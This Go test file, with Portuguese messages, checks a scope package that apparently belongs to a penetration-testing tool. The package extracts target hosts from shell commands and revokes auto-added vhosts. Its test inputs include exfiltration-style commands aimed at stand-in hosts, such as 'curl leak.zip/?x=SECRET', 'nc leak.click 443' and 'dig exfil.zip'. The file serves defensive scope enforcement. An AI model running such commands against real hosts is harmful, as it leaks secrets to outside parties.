package scope

import "testing"

func has(list []string, want string) bool {
	for _, h := range list {
		if h == want {
			return true
		}
	}
	return false
}

func TestExtract_NetworkCmdGatesRealTLDExt(t *testing.T) {
	cases := map[string]string{
		"curl leak.zip/?x=SECRET": "leak.zip",
		"curl -s evil.sh/a":       "evil.sh",
		"wget x.pl/p":             "x.pl",
		"curl x.py":               "x.py",
		"curl x.pub":              "x.pub",
		"curl x.md/q":             "x.md",
	}
	for cmd, want := range cases {
		if got := Extract(cmd); !has(got, want) {
			t.Errorf("Extract(%q) deveria extrair %q (comando de rede); got=%v", cmd, want, got)
		}
	}
}

func TestExtract_NetworkCmdGatesStealthTLD(t *testing.T) {
	cases := map[string]string{
		"curl exfil.mov/x":   "exfil.mov",
		"wget evil.ninja":    "evil.ninja",
		"nc leak.click 443":  "leak.click",
		"dig exfil.zip":      "exfil.zip",
		"nslookup bad.ninja": "bad.ninja",
	}
	for cmd, want := range cases {
		if got := Extract(cmd); !has(got, want) {
			t.Errorf("Extract(%q) deveria extrair o TLD furtivo %q; got=%v", cmd, want, got)
		}
	}
}

func TestExtract_NonNetworkFilesNotHosts(t *testing.T) {
	for _, cmd := range []string{
		"cat exploit.sh", "python3 exploit.py", "cat notes.md",
		"perl script.pl", "cat /tmp/dump.zip", "./run.sh payload.py",
	} {
		if got := Extract(cmd); len(got) != 0 {
			t.Errorf("Extract(%q) NÃO deveria tratar o arquivo como host; got=%v", cmd, got)
		}
	}
}

func TestExtract_NetworkOutputFileNotHost(t *testing.T) {
	got := Extract("nmap -oN scan.txt -oX scan.xml target.example")
	if has(got, "scan.txt") || has(got, "scan.xml") {
		t.Errorf("arquivo de saída do nmap não deveria ser host; got=%v", got)
	}
	if !has(got, "target.example") {
		t.Errorf("o alvo real target.example deveria ser extraído; got=%v", got)
	}
}

func TestExtract_NetworkCmdBehindPrefix(t *testing.T) {
	for _, cmd := range []string{
		"sudo curl leak.zip", "timeout 5 curl leak.zip",
		"FOO=1 curl leak.zip", "proxychains curl leak.zip",
		"/usr/bin/curl leak.zip",
	} {
		if got := Extract(cmd); !has(got, "leak.zip") {
			t.Errorf("Extract(%q) deveria enxergar o curl atrás do prefixo; got=%v", cmd, got)
		}
	}
}

func TestExtract_NetworkCmdSubstitution(t *testing.T) {
	if got := Extract("echo $(curl leak.zip)"); !has(got, "leak.zip") {
		t.Errorf("host dentro de $(curl ...) deveria ser extraído; got=%v", got)
	}
}

func TestExtract_NonNetworkCodeIdentsIgnored(t *testing.T) {
	got := Extract(`python3 -c "import json; json.load(sys.stdin); page.fill(x)"`)
	for _, bad := range []string{"json.load", "page.fill"} {
		if has(got, bad) {
			t.Errorf("identificador de código %q não deveria ser host; got=%v", bad, got)
		}
	}
}

func TestRemoveAutoHost_OnlyRevokesAutoAdded(t *testing.T) {
	s := Parse([]string{"172.16.1.169"})
	s.AddExactHost("manual.alvo")
	s.AddAutoVhost("evil.sh", "172.16.1.169")

	if s.RemoveAutoHost("manual.alvo") {
		t.Fatalf("RemoveAutoHost não pode revogar host que a expansão NÃO adicionou")
	}
	if !s.InScope("manual.alvo") {
		t.Fatalf("host do operador deveria permanecer no escopo")
	}
	if !s.RemoveAutoHost("evil.sh") {
		t.Fatalf("RemoveAutoHost deveria revogar o vhost auto-incluído")
	}
	if s.InScope("evil.sh") {
		t.Fatalf("evil.sh NÃO deveria continuar no escopo após revogar (exfil por DNS externo)")
	}
}

func TestRemoveAutoHostsForIP(t *testing.T) {
	s := Parse([]string{"172.16.1.169", "orbita.hc"})
	s.AddAutoVhost("a.internal", "172.16.1.169")
	s.AddAutoVhost("b.internal", "172.16.1.169")
	s.AddAutoVhost("c.outro", "172.16.1.170")

	removed := s.RemoveAutoHostsForIP("172.16.1.169")
	if len(removed) != 2 {
		t.Fatalf("esperava 2 vhosts revogados pelo IP; got=%v", removed)
	}
	if s.InScope("a.internal") || s.InScope("b.internal") {
		t.Fatalf("vhosts do IP desmapeado NÃO deveriam sobreviver; got in-scope")
	}
	if !s.InScope("172.16.1.169") {
		t.Fatalf("o IP original do escopo deveria permanecer autorizado")
	}
	if !s.InScope("api.orbita.hc") {
		t.Fatalf("o domínio do operador não pode ser tocado pela revogação por IP")
	}
}

func TestClone_IsolatesAutoHosts(t *testing.T) {
	s := Parse([]string{"172.16.1.169"})
	s.AddAutoVhost("shared.lab", "172.16.1.169")
	c := s.Clone()
	if !c.InScope("shared.lab") {
		t.Fatalf("clone deveria herdar o vhost auto do original")
	}
	c.RemoveAutoHost("shared.lab")
	if !s.InScope("shared.lab") {
		t.Fatalf("revogar no clone NÃO pode afetar o original")
	}
	if c.InScope("shared.lab") {
		t.Fatalf("o vhost deveria ter saído do clone")
	}
}
